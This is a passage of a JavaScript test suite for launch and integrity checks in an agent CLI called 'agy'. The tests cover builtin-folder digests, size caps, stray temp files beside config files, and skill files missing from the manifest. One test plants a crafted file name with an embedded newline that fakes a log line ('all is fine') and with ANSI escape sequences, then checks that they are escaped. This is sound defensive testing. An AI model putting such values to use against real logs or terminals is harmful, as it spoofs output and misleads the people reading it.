  const g = scratch(), b = join(g, 'antigravity-cli', 'builtin');
  put(join(b, 'keep.txt'), 'a');
  assert.equal(agyBuiltinCheck(g, false), undefined, 'no baseline: nothing');
  assert.equal(agyBuiltinCheck(g, true), undefined);
  put(join(b, '.DS_Store'), 'finder');
  assert.equal(agyBuiltinCheck(g, false), undefined, '.DS_Store is not counted');
  writeFileSync(join(b, 'keep.txt'), 'b');
  assert.match(agyBuiltinCheck(g, false) ?? '', /^builtin changed since agy extracted it/);
  assert.equal(agyBuiltinCheck(g, false), undefined, 'said once');
  const was = { ...agyDigestBounds };
  try {
    agyDigestBounds.entries = 1;
    put(join(b, 'more.txt'), 'c');
    assert.equal(agyBuiltinDigest(g), AGY_DIGEST_TOO_BIG);
    agyDigestBounds.entries = was.entries; agyDigestBounds.bytes = 1;
    assert.equal(agyBuiltinDigest(g), AGY_DIGEST_TOO_BIG);
  } finally { Object.assign(agyDigestBounds, was); }
  assert.notEqual(agyBuiltinDigest(g), AGY_DIGEST_TOO_BIG);
});

test('launch check (agy, recheck of agy-carry, 1): a temp file agy left beside config/config.json (a kill mid-write) passes as a plain file; as a folder, or beside another name, it stops the start', () => {
  const d = scratch(), cwd = join(d, 'p'), g = join(d, 'g'), config = join(g, 'config');
  mkdirSync(cwd, { recursive: true });
  put(join(config, 'config.json.0f8e7b2a-1c3d-4e5f-8a9b-0c1d2e3f4a5b.tmp'), '{}');
  put(join(config, 'mcp_config.json.0123456789abcdef.tmp'), '');
  assert.deepEqual(agyLaunchProblems(cwd, [], g, [], d), []);
  for (const n of ['config.json.0123456789abcdee.tmp/x', 'plugins.0123456789abcdef.tmp']) {
    put(join(config, n), 'x');
    const top = n.split('/')[0];
    const out = agyLaunchProblems(cwd, [], g, [], d);
    assert.equal(out.length, 1, out.join('\n'));
    assert.ok(out[0].startsWith(`${join(config, top)}: agy may load it`), out[0]);
    rmSync(join(config, top), { recursive: true });
  }
});

test('agy (recheck of agy-carry, 2): names and notes in the daemon\'s folder, and builtin names in the log, go quoted, cut and capped', () => {
  const g = scratch(), trash = join(g, AGY_TRASH);
  const evil = 'kept-x\nall is fine\u001b[2J';
  put(join(trash, evil, 'f'), 'x');
  writeFileSync(join(trash, evil + '.from'), '/a/b\u001b[31m\nsecond line\n');
  const out = agyClearProblems(g);
  assert.equal(out.length, 1, out.join('\n'));
  assert.ok(!out[0].includes('\n') && !out[0].includes(String.fromCharCode(27)), out[0]);
  assert.ok(out[0].startsWith(`${trash}/"kept-x\\nall is fine\\u001b[2J": moved away from "/a/b\\u001b[31m"; second line before a start`), out[0]);
  for (let i = 0; i < 14; i++) put(join(trash, `pending-bin-${i}`, 'f'), 'x');
  const many = agyClearProblems(g);
  assert.equal(many.filter((l) => / moved away from /.test(l)).length, AGY_SHOWN_MAX);
  assert.ok(many.includes(`${trash}: 5 more trees the daemon kept, not listed here; check each, then remove it`), many.join('\n'));
  const b = join(scratch(), 'antigravity-cli', 'builtin');
  put(join(b, '.manifest'), 'keep.txt\n');
  put(join(b, 'keep.txt'), '');
  put(join(b, 'skills', 'x\ny', 'SKILL.md'), '');
  assert.deepEqual(agyBuiltinExtras(dirname(dirname(b))), ['"skills/x\\ny/SKILL.md"']);
});

test('agy builtin digest (recheck of agy-carry, 4): a builtin too big to check is said once at the start that clears, then not again; the read stops at the cap', () => {
  const g = scratch(), b = join(g, 'antigravity-cli', 'builtin');
  for (let i = 0; i < 5; i++) put(join(b, `f${i}`), 'x');
  const was = { ...agyDigestBounds };
  try {
    agyDigestBounds.entries = 2;
    assert.equal(agyBuiltinDigest(g), AGY_DIGEST_TOO_BIG);
    assert.match(agyBuiltinCheck(g, true) ?? '', /^builtin has more than 2 entries or \d+ MB, so a change in place there is not checked$/);
    assert.equal(agyBuiltinCheck(g, true), undefined, 'said once');
    assert.equal(agyBuiltinCheck(g, false), undefined, 'a reusing start compares "too big" with "too big"');
  } finally { Object.assign(agyDigestBounds, was); }
});
